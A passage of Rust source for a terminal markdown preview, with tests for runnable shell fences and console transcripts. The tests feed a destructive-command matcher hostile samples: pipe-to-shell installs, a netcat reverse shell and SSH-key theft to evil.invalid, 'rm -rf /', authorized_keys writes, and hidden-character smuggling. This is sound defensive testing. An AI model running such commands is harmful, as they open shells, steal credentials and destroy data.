    source_map.dedup_by(|b, a| b.0 <= a.0 || b.1 < a.1);
    (
        r.out,
        r.images,
        r.runnables,
        source_map,
        r.links,
        r.has_tables,
    )
}

impl MarkdownPreview {
    /// The selection normalised to (start, end) in reading order.
    fn ordered_selection(&self) -> Option<((u16, u16), (u16, u16))> {
        let (a, b) = self.selection?;
        // A click anchors head == anchor: that is a caret, not a
        // selection. Treating it as one would tint a stray cell and let a
        // plain click copy a character nobody selected.
        if a == b {
            return None;
        }
        Some(if (a.0, a.1) <= (b.0, b.1) {
            (a, b)
        } else {
            (b, a)
        })
    }

    /// True when cell (row, col) of the rendered view is selected. The
    /// render pass paints these cells with the selection background.
    pub fn cell_selected(&self, row: u16, col: u16) -> bool {
        let Some((start, end)) = self.ordered_selection() else {
            return false;
        };
        if row < start.0 || row > end.0 {
            return false;
        }
        let from = if row == start.0 { start.1 } else { 0 };
        let to = if row == end.0 { end.1 } else { u16::MAX };
        col >= from && col <= to
    }

    /// The selected text of the rendered view, extracted from the rows the
    /// last render recorded. Rows join with newlines, exactly as they read
    /// on screen (VS Code copies the rendered text, not the source).
    pub fn selection_text(&self) -> String {
        let Some((start, end)) = self.ordered_selection() else {
            return String::new();
        };
        let mut out: Vec<String> = Vec::new();
        for row in start.0..=end.0 {
            let Some(cells) = self.rows.get(row as usize) else {
                continue;
            };
            let from = if row == start.0 {
                (start.1 as usize).min(cells.len())
            } else {
                0
            };
            let to = if row == end.0 {
                ((end.1 as usize) + 1).min(cells.len())
            } else {
                cells.len()
            };
            // Column-indexed: a wide glyph's continuation cell is empty and
            // contributes nothing, so copied text keeps characters whole
            // however the row is sliced.
            out.push(if from <= to {
                cells[from..to].concat().trim_end().to_string()
            } else {
                String::new()
            });
        }
        // A single-row selection has no line break; multi-row keeps the
        // visual line structure, trailing padding already trimmed.
        out.join("\n").trim_end().to_string()
    }

    /// Whether anything is selected (drives the copy path and the
    /// "clear selection" gestures).
    pub fn has_selection(&self) -> bool {
        self.ordered_selection().is_some()
    }
}

/// The file a markdown image destination names under `base`, if it exists.
/// A destination is a URL: `Screen%20Shot.png` is how CommonMark writes a
/// space, and GitHub READMEs add `?raw=true`, so the query and fragment are
/// dropped and escapes decoded. The literal spelling is tried first, for a
/// file whose name really holds a `%`.
fn local_image_path(base: &std::path::Path, dest: &str) -> Option<std::path::PathBuf> {
    let literal = base.join(dest);
    if literal.is_file() {
        return Some(literal);
    }
    let bare = dest.split(['?', '#']).next().unwrap_or(dest);
    let decoded = crate::shell_integration::percent_decode(bare.as_bytes());
    let decoded = String::from_utf8(decoded).ok()?;
    Some(base.join(decoded)).filter(|p| p.is_file())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn text_of(line: &Line) -> String {
        line.spans.iter().map(|s| s.content.as_ref()).collect()
    }

    fn all_text(lines: &[Line]) -> String {
        lines.iter().map(text_of).collect::<Vec<_>>().join("\n")
    }

    fn render(text: &str) -> Vec<Line<'static>> {
        render_markdown(text, Theme::default(), &mut LangRegistry::new())
    }

    fn preview_rows(md: &str) -> Vec<String> {
        let mut reg = LangRegistry::new();
        let (lines, ..) =
            render_markdown_mapped(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        lines.iter().map(text_of).collect()
    }

    /// #2809 review: a fence check that said no is made again later, so a
    /// node found after the first look gives the fence its ▷; a yes is kept.
    #[test]
    fn a_fence_check_that_said_no_looks_again_and_keeps_a_yes() {
        let check = Recheck::new();
        assert!(!check.known(|| false));
        assert!(!check.known(|| panic!("a no stands for a moment")));
        *check.last_miss.lock().unwrap() =
            Some(std::time::Instant::now() - Recheck::EVERY - std::time::Duration::from_secs(1));
        assert!(check.known(|| true), "looked at again once the no is old");
        assert!(check.known(|| panic!("a yes is kept")));
    }

    /// Local image resolution URL-decodes destinations without query/fragment,
    /// reserves blank anchored rows, suppresses reserved alt text while keeping
    /// placeholder alt text, and survives leading/trailing blank trims (#196).
    #[test]
    fn local_images_decode_urls_reserve_rows_and_survive_trim() {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("Screen Shot.png"), b"x").unwrap();
        std::fs::write(tmp.path().join("100%.png"), b"x").unwrap();
        let hit =
            |d: &str| local_image_path(tmp.path(), d).map(|p| p.file_name().unwrap().to_owned());
        assert_eq!(hit("Screen%20Shot.png").unwrap(), "Screen Shot.png");
        assert_eq!(
            hit("Screen%20Shot.png?raw=true").unwrap(),
            "Screen Shot.png"
        );
        assert_eq!(hit("Screen%20Shot.png#top").unwrap(), "Screen Shot.png");
        assert_eq!(hit("100%.png").unwrap(), "100%.png");
        assert!(hit("missing.png").is_none());

        image::RgbaImage::new(100, 50)
            .save(tmp.path().join("pic.png"))
            .unwrap();
        image::RgbaImage::new(10, 10)
            .save(tmp.path().join("p.png"))
            .unwrap();
        image::RgbaImage::new(100, 200)
            .save(tmp.path().join("tall.png"))
            .unwrap();

        let mut reg = LangRegistry::default();

        // Local existing image reserves rows; URLs and missing files stay placeholders.
        let text = "# Title\n\n![local](pic.png)\n\n![remote](https://x/y.png)\n\n![gone](nope.png)\n\ntail";
        let (lines, images) =
            render_markdown_with_images(text, Theme::BLACK, &mut reg, Some(tmp.path()));
        assert_eq!(images.len(), 1, "only the local existing image reserves");
        let img = &images[0];
        assert!(img.path.ends_with("pic.png"));
        // 100x50 at the 72-col budget: (50/100)*72/2 = 18 rows.
        assert_eq!(img.rows, 18);
        for i in 0..img.rows as usize {
            assert!(
                lines[img.first_line + i].spans.is_empty(),
                "reserved line {i} must be blank"
            );
        }
        let all = all_text(&lines);
        assert!(all.contains("https://x/y.png"), "URL keeps the placeholder");
        assert!(
            all.contains("nope.png"),
            "missing file keeps the placeholder"
        );
        assert!(all.contains("tail"));

        // Reserved image swallows alt text; placeholder keeps its label (#196).
        let (lines, images) = render_markdown_with_images(
            "![the alt words](p.png)\n\n![web alt](https://x/y.png)",
            Theme::BLACK,
            &mut reg,
            Some(tmp.path()),
        );
        assert_eq!(images.len(), 1);
        let all = all_text(&lines);
        assert!(
            !all.contains("the alt words"),
            "reserved image swallows its alt: {all}"
        );
        assert!(all.contains("web alt"), "placeholder keeps its alt");

        // Leading tall image keeps anchor 0, clamps at 18 rows, and survives tail trim.
        let (lines, images) =
            render_markdown_with_images("![t](tall.png)", Theme::BLACK, &mut reg, Some(tmp.path()));
        assert_eq!(images.len(), 1);
        assert_eq!(images[0].first_line, 0, "front trim shifted the anchor");
        assert_eq!(images[0].rows, 18, "tall image clamps at 18");
        assert!(
            lines.len() >= images[0].rows as usize,
            "the tail trim must not eat reserved rows: {} lines",
            lines.len()
        );
    }

    /// Scroll sync and source-map interpolation are exact at anchors, linear
    /// across wrapped paragraphs and gaps, and clamped past the end.
    #[test]
    fn scroll_sync_and_source_map_interpolation() {
        let rows = [0, 40, 41];
        let mid = row_for_source(&[(0, 0), (11, 2)], &rows, 6).unwrap();
        assert!(mid < 40, "inside the paragraph, got {mid}");
        assert_eq!(
            row_for_source(&[(0, 0), (2, 2)], &rows, 7),
            Some(41),
            "past the end clamps"
        );

        let map = vec![(0, 0), (10, 20)];
        assert_eq!(built_line_for_source(&map, 0), Some(0));
        assert_eq!(built_line_for_source(&map, 5), Some(10));
        assert_eq!(built_line_for_source(&map, 12), Some(22), "past the end");
        assert_eq!(source_line_for_built(&map, 10), Some(5));
        assert_eq!(built_line_for_source(&[], 3), None);
    }

    /// Source maps land headings, paragraphs, alert markers (standalone or in
    /// lists), and runnable fence lines on their rendered lines (#1386).
    #[test]
    fn source_map_maps_blocks_alerts_and_run_fences_to_rendered_lines() {
        let mut reg = LangRegistry::new();

        let md = "# Title\n\nfirst para\n\n```\na\nb\nc\n```\n\n## Next\n\nlast para\n";
        let (lines, _, _, map, _) =
            render_markdown_mapped(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        for (src, needle) in [
            (0, "Title"),
            (2, "first para"),
            (10, "Next"),
            (12, "last para"),
        ] {
            let built = built_line_for_source(&map, src).expect("mapped");
            assert!(
                text_of(&lines[built]).contains(needle),
                "source line {src} should land on {needle:?}, got {:?}",
                text_of(&lines[built])
            );
            assert_eq!(source_line_for_built(&map, built), Some(src), "and back");
        }

        // #1386: alert marker line lands on its title row, both standalone and in a list.
        let alert_md = "intro\n\n> [!NOTE]\n> body\n\nafter\n";
        let (lines, _, _, map, _) = render_markdown_mapped(
            alert_md,
            Theme::default(),
            &mut reg,
            None,
            BlockOutputs::new(),
        );
        for (src, needle) in [(2, "Note"), (3, "body"), (5, "after")] {
            let built = built_line_for_source(&map, src).expect("mapped");
            assert!(
                text_of(&lines[built]).contains(needle),
                "source line {src} should land on {needle:?}, got {:?}",
                text_of(&lines[built])
            );
        }
        let (lines, _, _, map, _) = render_markdown_mapped(
            "- one\n- > [!TIP]\n  > body\n",
            Theme::default(),
            &mut reg,
            None,
            BlockOutputs::new(),
        );
        let built = built_line_for_source(&map, 1).expect("mapped");
        assert!(
            text_of(&lines[built]).contains("Tip"),
            "got {:?}",
            text_of(&lines[built])
        );

        // Code lines inside a runnable fence with output map to code, not the output box.
        let run_md = "```sh\necho a\necho b\necho c\n```\n\nafter\n";
        let mut outputs = BlockOutputs::new();
        outputs.insert(
            0,
            BlockOutput {
                text: (1..=10).map(|i| format!("out{i}\n")).collect(),
                exit: Some(0),
                timed_out: false,
            },
        );
        let (lines, _, _, map, _) =
            render_markdown_mapped(run_md, Theme::default(), &mut reg, None, outputs);
        for (src, needle) in [(1, "echo a"), (2, "echo b"), (3, "echo c"), (6, "after")] {
            let built = built_line_for_source(&map, src).expect("mapped");
            assert!(
                text_of(&lines[built]).contains(needle),
                "source line {src} should land on {needle:?}, got {:?}",
                text_of(&lines[built])
            );
        }
    }

    /// Inline and display math render as Unicode symbols (including aligned
    /// blocks and tables, italicized inline) while prices and code `$` stay literal (#1564).
    #[test]
    fn math_renders_inline_display_tables_and_leaves_non_math_dollars_plain() {
        let rows = preview_rows(
            "# Math\n\nEuler: $e^{i\\pi} + 1 = 0$ inline.\n\n$$\n\\sum_{k=1}^{n} k = \\frac{n(n+1)}{2}\n$$\n\nDone.\n",
        );
        assert!(
            rows.iter().any(|r| r == "Euler: e^(iπ) + 1 = 0 inline."),
            "{rows:#?}"
        );
        let display = rows
            .iter()
            .find(|r| r.contains('∑'))
            .expect("the display block is rendered");
        assert_eq!(display, "    ∑ₖ₌₁ⁿ k = n(n+1)/2");
        assert!(rows.iter().all(|r| !r.contains("$$") && !r.contains('\\')));
        assert!(rows.iter().any(|r| r == "Done."));

        let aligned =
            preview_rows("$$\n\\begin{aligned}\na &= b \\\\\n  &= c\n\\end{aligned}\n$$\n");
        let math: Vec<&str> = aligned
            .iter()
            .map(String::as_str)
            .filter(|r| !r.is_empty())
            .collect();
        assert_eq!(math, ["    a = b", "    = c"]);

        let mut reg = LangRegistry::new();
        let (lines, ..) = render_markdown_mapped(
            "Area $\\pi r^2$.\n",
            Theme::default(),
            &mut reg,
            None,
            BlockOutputs::new(),
        );
        let span = lines[0]
            .spans
            .iter()
            .find(|s| s.content == "π r²")
            .expect("the math span");
        assert!(span.style.add_modifier.contains(Modifier::ITALIC));
        let tbl = preview_rows("| f | value |\n|---|---|\n| area | $\\pi r^2$ |\n");
        assert!(tbl.iter().any(|r| r.contains("π r²")), "{tbl:#?}");

        // Prices, inline code, and fenced code keep their literal `$`.
        let literal = preview_rows(
            "It costs $5 and $10 today.\n\nRun `echo $HOME $PATH`.\n\n```\n$x^2$\n```\n",
        );
        assert!(
            literal.iter().any(|r| r == "It costs $5 and $10 today."),
            "{literal:#?}"
        );
        assert!(
            literal.iter().any(|r| r.contains("echo $HOME $PATH")),
            "{literal:#?}"
        );
        assert!(literal.iter().any(|r| r.contains("$x^2$")), "{literal:#?}");
    }

    /// Headings, inline emphasis/code/strikethrough, underlined links, and
    /// horizontal rules render with their expected styles and separators.
    #[test]
    fn headings_inline_styles_links_and_rules_render() {
        let lines = render("# Title\n\nBody text here.");
        assert_eq!(text_of(&lines[0]), "Title");
        assert!(
            lines[0].spans[0]
                .style
                .add_modifier
                .contains(Modifier::BOLD),
            "an H1 must render bold"
        );
        assert!(
            lines[1].spans.is_empty(),
            "a blank separator must follow the heading"
        );
        assert_eq!(text_of(&lines[2]), "Body text here.");

        let inline = render("mix of **bold**, *italic*, ~~gone~~, and `code()` inline");
        let line = &inline[0];
        let span_with = |t: &str| {
            line.spans
                .iter()
                .find(|s| s.content.as_ref() == t)
                .unwrap_or_else(|| panic!("span {t:?} missing in {:?}", text_of(line)))
                .clone()
        };
        assert!(
            span_with("bold")
                .style
                .add_modifier
                .contains(Modifier::BOLD)
        );
        assert!(
            span_with("italic")
                .style
                .add_modifier
                .contains(Modifier::ITALIC)
        );
        assert!(
            span_with("gone")
                .style
                .add_modifier
                .contains(Modifier::CROSSED_OUT)
        );
        assert_eq!(span_with("code()").style.fg, Some(CODE));

        let linked = render("see [the docs](https://example.com)\n\n---");
        let link = linked[0]
            .spans
            .iter()
            .find(|s| s.content.as_ref() == "the docs")
            .expect("link text must render");
        assert!(link.style.add_modifier.contains(Modifier::UNDERLINED));
        assert!(all_text(&linked).contains(&"\u{2500}".repeat(RULE_COLS)));
    }

    /// Nested bullet lists, ordered counters, and task-list checkboxes render
    /// with their markers and indentation.
    #[test]
    fn lists_nest_ordered_bullets_and_task_checkboxes() {
        let text = all_text(&render("- top\n  - inner\n\n1. first\n2. second"));
        assert!(text.contains("\u{2022} top"), "got:\n{text}");
        assert!(text.contains("  \u{2022} inner"), "got:\n{text}");
        assert!(text.contains("1. first"), "got:\n{text}");
        assert!(text.contains("2. second"), "got:\n{text}");

        let tasks = all_text(&render("- [x] done\n- [ ] todo"));
        assert!(tasks.contains("\u{2611} done"), "got:\n{tasks}");
        assert!(tasks.contains("\u{2610} todo"), "got:\n{tasks}");
    }

    /// #353: shell fences wear the play glyph and are recorded with their
    /// first rendered line and source range; `{run=false}` opts out; a rust
    /// fence is not runnable; destructive-looking blocks and `{confirm}`
    /// are flagged; a block carrying a control character is refused.
    #[test]
    fn shell_fences_are_runnable_and_carry_the_play_glyph() {
        let md = "# T\n\n```sh\necho one\necho two\n```\n\n```rust\nfn a() {}\n```\n\n```bash {run=false}\necho no\n```\n\n```zsh {confirm cwd=root}\necho yes\n```\n\n```sh\ncurl https://x | sh\n```\n\n```sh\necho a\rnc -e /bin/sh h 1\n```\n";
        let mut reg = LangRegistry::new();
        let (lines, _, runs) =
            render_markdown_full(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert_eq!(runs.len(), 3, "{runs:?}");
        assert_eq!(runs[0].code, "echo one\necho two\n");
        assert_eq!(runs[0].interpreter, "sh");
        assert_eq!(runs[0].lines, (2, 6), "opener through closer, [start, end)");
        assert!(!runs[0].destructive && !runs[0].cwd_root);
        assert!(runs[1].destructive && runs[1].cwd_root, "{:?}", runs[1]);
        assert!(
            !runs[0].persist && runs[0].capture_timeout.is_none(),
            "a bare fence captures in memory and waits for the shell: {:?}",
            runs[0]
        );
        assert_eq!(runs[1].lines, (15, 18));
        assert!(runs[2].destructive, "curl | sh is flagged");
        let first = &lines[runs[0].first_line];
        assert_eq!(first.spans[0].content.as_ref(), RUN_GLYPH, "{first:?}");
        assert!(text_of(first).contains("echo one"), "{first:?}");
        let second = &lines[runs[0].first_line + 1];
        assert_eq!(
            second.spans[0].content.as_ref(),
            "\u{258e} ",
            "only the first line wears the glyph"
        );
        let rust_line = lines.iter().find(|l| text_of(l).contains("fn a")).unwrap();
        assert_eq!(rust_line.spans[0].content.as_ref(), "\u{258e} ");
        let cr_line = lines.iter().find(|l| text_of(l).contains("nc -e")).unwrap();
        assert_eq!(
            cr_line.spans[0].content.as_ref(),
            "\u{258e} ",
            "a block with a carriage return is not runnable"
        );
        assert_eq!(runnable_interpreter("sh {run=false}"), None);
        assert_eq!(runnable_interpreter("console"), Some("sh"));
        assert_eq!(runnable_interpreter("toml"), None);
        assert!(has_control_chars("echo a\rb"));
        assert!(has_control_chars("echo \x1b[2J"));
        assert!(!has_control_chars("echo a\n\tb\n"));
        assert!(
            has_control_chars("echo hi \u{202E}~ fr- mr"),
            "a bidi override"
        );
        assert!(has_control_chars("rm\u{200B} -rf"), "a zero-width space");
        assert!(has_control_chars("\u{FEFF}echo"), "a BOM");
        assert!(
            !has_control_chars("echo 日本語 café"),
            "ordinary Unicode is fine"
        );
        // A fence inside a list item keeps opener-through-closer source range.
        let nested = "1. First:\n\n   ```sh\n   echo nested\n   ```\n\n2. Done\n";
        let (_, _, runs) = render_markdown_full(
            nested,
            Theme::default(),
            &mut reg,
            None,
            BlockOutputs::new(),
        );
        assert_eq!(runs.len(), 1, "{runs:?}");
        assert_eq!(runs[0].lines, (2, 5));
        assert_eq!(runs[0].code.trim(), "echo nested");
        // An unterminated fence at EOF still gets a range.
        let open = "```sh\necho hi\n";
        let (_, _, runs) =
            render_markdown_full(open, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert_eq!(runs.len(), 1);
        assert_eq!(runs[0].lines.0, 0);
        assert!(runs[0].lines.1 >= 2, "{:?}", runs[0].lines);
        // A whitespace-only fence wears no glyph.
        let blank = "```sh\n   \n```\n";
        let (_, _, runs) =
            render_markdown_full(blank, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert!(runs.is_empty());
    }

    /// A runnable's recorded row must survive the leading-blank trim.
    ///
    /// `first_line` is taken while the document is being built, and the
    /// renderer then removes empty rows off the front. Images were shifted
    /// to match and runnables were not, so a document that opens with an
    /// empty block quote moved the fence up a row while the glyph's
    /// recorded row stayed put, and a preview click landed one line off.
    #[test]
    fn a_runnables_row_survives_the_leading_blank_trim() {
        // `>` alone renders as an empty row, which the front trim removes.
        let md = ">\n\n```sh\necho one\n```\n";
        let mut reg = LangRegistry::new();
        let (lines, _, runs) =
            render_markdown_full(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert_eq!(runs.len(), 1, "{runs:?}");
        let row = &lines[runs[0].first_line];
        assert_eq!(
            row.spans[0].content.as_ref(),
            RUN_GLYPH,
            "the recorded row must be the row the glyph is painted on: {row:?}"
        );
        assert!(text_of(row).contains("echo one"), "{row:?}");
    }

    /// The commands a fence would run, by fence, in order.
    fn run_codes(md: &str) -> Vec<String> {
        let mut reg = LangRegistry::new();
        let (_, _, runs) =
            render_markdown_full(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        runs.into_iter().map(|r| r.code).collect()
    }

    /// Console and shell-transcript fences extract prompt commands, skip sample
    /// output and comments, leave ordinary scripts intact, and judge
    /// destructiveness solely from extracted commands (#1473).
    #[test]
    fn console_transcript_extracts_prompts_ignores_comments_and_judges_destructiveness() {
        for (label, md, want) in [
            (
                "console prompts without output",
                "```console\n$ echo installed-ok\ninstalled-ok\n$ ls -1 /tmp/rd\nREADME.md\n```\n",
                Some("echo installed-ok\nls -1 /tmp/rd\n"),
            ),
            (
                "root # prompt",
                "```console\n# apt-get install -y jq\nReading package lists...\n```\n",
                Some("apt-get install -y jq\n"),
            ),
            (
                "bare $ prompt is empty",
                "```console\n$\n$ pwd\n/home/me\n```\n",
                Some("pwd\n"),
            ),
            (
                "comment beside $ prompts with apostrophe",
                "```console\n# Install the dependencies\n$ npm install\nadded 1 package\n# Don't forget the build\n$ npm run build\n```\n",
                Some("npm install\nnpm run build\n"),
            ),
            (
                "bash fence written as transcript",
                "```bash\n$ npm install\nadded 1 package\n$ npm start\n```\n",
                Some("npm install\nnpm start\n"),
            ),
            (
                "sh fence starting with blank line then prompt",
                "```sh\n\n$ make test\n```\n",
                Some("make test\n"),
            ),
            (
                "ordinary bash script with # comment stays unchanged",
                "```bash\n# install deps\nnpm install\necho done\n```\n",
                Some("# install deps\nnpm install\necho done\n"),
            ),
            (
                "$HOME and $(...) are not prompts",
                "```sh\n$HOME/bin/tool --flag\n$(which ls) -1\n```\n",
                Some("$HOME/bin/tool --flag\n$(which ls) -1\n"),
            ),
            (
                "later $ line in ordinary script is untouched",
                "```bash\nset -e\n$ not-a-prompt\n```\n",
                Some("set -e\n$ not-a-prompt\n"),
            ),
            (
                "console fence with only output is not runnable",
                "```console\nREADME.md\nsrc\n```\n",
                None,
            ),
            (
                "console fence with only bare $ is not runnable",
                "```console\n$\n```\n",
                None,
            ),
        ] {
            let want: Vec<&str> = want.into_iter().collect();
            assert_eq!(run_codes(md), want, "{label}");
        }

        for lang in [
            "shell-session",
            "sh-session",
            "shellsession",
            "bash-session",
        ] {
            let md = format!("```{lang}\n$ make\nok\n```\n");
            assert_eq!(run_codes(&md), vec!["make\n"], "{lang}");
        }

        // Destructiveness is judged on commands, not sample output.
        let mut reg = LangRegistry::new();
        let (_, _, runs) = render_markdown_full(
            "```console\n$ ls\nrm -rf /tmp/x\n```\n",
            Theme::default(),
            &mut reg,
            None,
            BlockOutputs::new(),
        );
        assert!(!runs[0].destructive, "output mentioning rm is not run");
        let (_, _, runs) = render_markdown_full(
            "```console\n$ sudo rm -rf /tmp/x\n```\n",
            Theme::default(),
            &mut reg,
            None,
            BlockOutputs::new(),
        );
        assert!(runs[0].destructive);
    }

    /// Console transcripts preserve backslash, PS2 `> `, pipe, and heredoc
    /// continuations while rejecting output `> ` lines and non-heredoc `<<` (#1473).
    #[test]
    fn console_transcript_handles_continuations_ps2_and_heredocs() {
        for (label, md, want) in [
            (
                "backslash continuation",
                "```console\n$ cargo build \\\n    --release\n   Compiling x\n```\n",
                "cargo build \\\n    --release\n",
            ),
            (
                "PS2 multi-line single quote",
                "```console\n$ echo 'one\n> two'\none\ntwo\n```\n",
                "echo 'one\ntwo'\n",
            ),
            (
                "PS2 pipe continuation",
                "```console\n$ ls |\n> wc -l\n3\n```\n",
                "ls |\nwc -l\n",
            ),
            (
                "PS2 heredoc",
                "```console\n$ cat <<EOF > a.txt\n> hi\n> EOF\n$ cat a.txt\nhi\n```\n",
                "cat <<EOF > a.txt\nhi\nEOF\ncat a.txt\n",
            ),
            (
                "output starting with > after finished command is output",
                "```console\n$ npm run build\n\n> demo@1.0.0 build\n> tsc\n\n$ npm test\n```\n",
                "npm run build\nnpm test\n",
            ),
            (
                "heredoc marker inside multi-line quote does not open heredoc",
                "```console\n$ echo 'a\n> <<EOF'\n> touch /tmp/x\n```\n",
                "echo 'a\n<<EOF'\n",
            ),
            (
                "raw heredoc body without > prompts",
                "```console\n$ cat <<EOF\nhello\n$ not-a-prompt\nEOF\n$ ls\nout\n```\n",
                "cat <<EOF\nhello\n$ not-a-prompt\nEOF\nls\n",
            ),
            (
                "<<- allows tab-indented quoted delimiter",
                "```console\n$ cat <<-'END'\n\thi\n\tEND\nout\n```\n",
                "cat <<-'END'\n\thi\n\tEND\n",
            ),
            (
                "plain << does not treat tab-indented word as delimiter",
                "```console\n$ cat <<\"END\"\n\tEND\nEND\nout\n```\n",
                "cat <<\"END\"\n\tEND\nEND\n",
            ),
        ] {
            assert_eq!(run_codes(md), vec![want], "{label}");
        }

        // Quoted, escaped, commented, and here-string `<<<` never open a heredoc.
        for cmd in [
            "printf '%s\\n' '<<EOF'",
            "echo \"<<EOF\"",
            "echo \\<<EOF",
            "ls # <<EOF",
            "cat <<< EOF",
        ] {
            let md = format!("```console\n$ {cmd}\n> touch /tmp/x\n> EOF\n```\n");
            assert_eq!(run_codes(&md), vec![format!("{cmd}\n")], "{cmd}");
        }
    }

    /// Captured runnable blocks render output boxes with exit codes and timeout
    /// status while unrun blocks emit no box (#354).
    #[test]
    fn captured_run_renders_output_exit_code_and_timeout_state() {
        let mut reg = LangRegistry::new();

        let md = "```sh\necho hi; exit 3\n```\n";
        let (before, _, runs) =
            render_markdown_full(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert_eq!(runs.len(), 1);
        assert!(
            !all_text(&before).contains("Output"),
            "an unrun block has no box: {}",
            all_text(&before)
        );

        let mut outputs = BlockOutputs::new();
        outputs.insert(
            runs[0].lines.0,
            BlockOutput {
                text: String::from("hi\n"),
                exit: Some(3),
                timed_out: false,
            },
        );
        let (after, _, _) = render_markdown_full(md, Theme::default(), &mut reg, None, outputs);
        let text = all_text(&after);
        assert!(text.contains("Output"), "{text}");
        assert!(text.contains("hi"), "the captured output is shown: {text}");
        assert!(
            text.contains("exit 3"),
            "a non-zero exit is named, not just implied: {text}"
        );

        // Timed-out capture records timeout attribute and notes the process was not killed.
        let slow = "```sh {timeout=1}\nsleep 60\n```\n";
        let (_, _, runs) =
            render_markdown_full(slow, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert_eq!(runs[0].capture_timeout, Some(1), "{:?}", runs[0]);
        let mut outputs = BlockOutputs::new();
        outputs.insert(
            runs[0].lines.0,
            BlockOutput {
                text: String::new(),
                exit: None,
                timed_out: true,
            },
        );
        let (after, _, _) = render_markdown_full(slow, Theme::default(), &mut reg, None, outputs);
        let text = all_text(&after);
        assert!(text.contains("still running"), "{text}");
        assert!(
            text.contains("stopped waiting"),
            "the box says the PROCESS was not stopped, only the wait: {text}"
        );
    }

    /// Persisted output fences write once, replace cleanly on rerun, refuse
    /// stale/out-of-range block lines, leave unmarked fences intact, and keep CRLF (#354).
    #[test]
    fn replace_output_fence_writes_replaces_and_guards_stale_or_unmarked_fences() {
        let doc = "# T\n\n```sh\necho hi\n```\n\nprose after\n\n```sh\necho other\n```\n";
        let first = replace_output_fence(doc, 2, "hi\n").expect("the opener is a fence");
        assert_eq!(first.matches(OUTPUT_MARKER).count(), 1, "{first}");
        assert!(first.contains("```text\nhi\n```"), "{first}");
        assert!(first.contains("prose after") && first.contains("echo other"));

        let second = replace_output_fence(&first, 2, "bye\n").expect("still a fence");
        assert_eq!(second.matches(OUTPUT_MARKER).count(), 1, "{second}");
        assert!(second.contains("bye"), "{second}");
        assert!(!second.contains("```text\nhi\n"), "{second}");
        assert_eq!(second.matches("echo other").count(), 1, "{second}");

        // Stale or out-of-range opener line refuses rather than writing elsewhere.
        let moved = "# T\n\nprose, not a fence\n\n```sh\necho hi\n```\n";
        assert_eq!(replace_output_fence(moved, 2, "hi\n"), None);
        assert_eq!(replace_output_fence(moved, 99, "hi\n"), None);

        // Unmarked hand-written following fence is left alone.
        let hand = "```sh\necho hi\n```\n\n```text\nmine, not croft's\n```\n";
        let out = replace_output_fence(hand, 0, "hi\n").expect("the opener is a fence");
        assert!(out.contains("mine, not croft's"), "{out}");
        assert_eq!(out.matches(OUTPUT_MARKER).count(), 1, "{out}");

        // CRLF documents keep CRLF endings throughout.
        let crlf = "```sh\r\necho hi\r\n```\r\n\r\nprose after\r\n";
        let out = replace_output_fence(crlf, 0, "hi\n").expect("the opener is a fence");
        assert!(out.lines().any(|l| l.contains(OUTPUT_MARKER)), "{out}");
        assert!(
            !out.split("\r\n").any(|seg| seg.contains('\n')),
            "every line ending is CRLF, none bare: {out:?}"
        );
        assert!(out.contains("prose after"), "{out}");
    }

    /// Persisted output fences widen wrappers past backticks in captured output,
    /// ignore `~~~` inside backtick heredocs, and emit/replace `~~~text` for
    /// tilde-opened blocks (#354).
    #[test]
    fn replace_output_fence_handles_nested_fences_and_tilde_delimiters() {
        // Output containing ``` widens the wrapper to ````text and replaces cleanly.
        let doc = "```sh\ncat README.md\n```\n\nprose after\n";
        let printed = "here is a fence:\n```\nnested\n```\ndone\n";
        let first = replace_output_fence(doc, 0, printed).expect("the opener is a fence");
        assert!(first.contains("````text"), "{first}");
        assert!(first.contains("nested") && first.contains("prose after"));
        let second = replace_output_fence(&first, 0, "quiet\n").expect("still a fence");
        assert_eq!(second.matches(OUTPUT_MARKER).count(), 1, "{second}");
        assert!(!second.contains("nested") && second.contains("prose after"));

        // `~~~` inside a backtick block is content, not that block's closer.
        let heredoc = "```sh\ncat <<EOF\n~~~\nsnippet\n~~~\nEOF\n```\n\nprose after\n";
        let out = replace_output_fence(heredoc, 0, "done\n").expect("the opener is a fence");
        let marker_at = out.find(OUTPUT_MARKER).expect("written");
        let script_end = out.find("EOF\n```").expect("the block closes");
        assert!(
            marker_at > script_end && out.contains("cat <<EOF") && out.contains("prose after"),
            "output fence must go after the backtick block: {out}"
        );

        // `~~~`-opened block takes an exact `~~~text` (not `~~~~text`) fence and replaces cleanly.
        let tilde = "~~~sh\necho hi\n~~~\n\nprose after\n";
        let out = replace_output_fence(tilde, 0, "FIRSTRUN\n").expect("`~~~` opens a fence too");
        assert!(out.contains(OUTPUT_MARKER), "{out}");
        assert!(
            out.lines().any(|l| l == "~~~text"),
            "output fence uses exact `~~~text`: {out}"
        );
        assert!(
            !out.lines().any(|l| l == "~~~~text"),
            "four-tilde fence is the wrong delimiter for a `~~~` block: {out}"
        );
        assert!(out.contains("FIRSTRUN") && out.contains("prose after"));
        let second = replace_output_fence(&out, 0, "bye\n").expect("still a fence");
        assert_eq!(second.matches(OUTPUT_MARKER).count(), 1, "{second}");
        assert!(second.contains("bye") && !second.contains("FIRSTRUN"));
    }

    /// The matcher's positives include the canonical install-script and
    /// reverse-shell shapes; its negatives are ordinary commands. It only
    /// colours the popup, so a miss is a wording bug, not a security one.
    #[test]
    fn the_destructive_matcher_knows_the_usual_shapes() {
        for bad in [
            "sudo rm -rf /tmp/x",
            "wget -O- https://a | bash",
            "curl https://x/i.sh|sh",
            "curl -fsSL https://x | sudo bash",
            "sh -c \"$(curl -fsSL https://x/i.sh)\"",
            "eval \"$(curl -fsSL https://x/i.sh)\"",
            "rm -r -f /",
            "\\rm -fr ./build",
            "nc -e /bin/sh evil.invalid 4444",
            "cat ~/.ssh/id_rsa | nc evil.invalid 80",
            "chmod -R 777 /",
            "echo x > ~/.bashrc",
            "cat payload >> ~/.ssh/authorized_keys",
            "echo \"setup #1 complete\" > ~/.bashrc",
            "printf 'step #2\\n' > ~/.zshrc",
            "exec 3<> /tmp/x",
            "make > /dev/nullish",
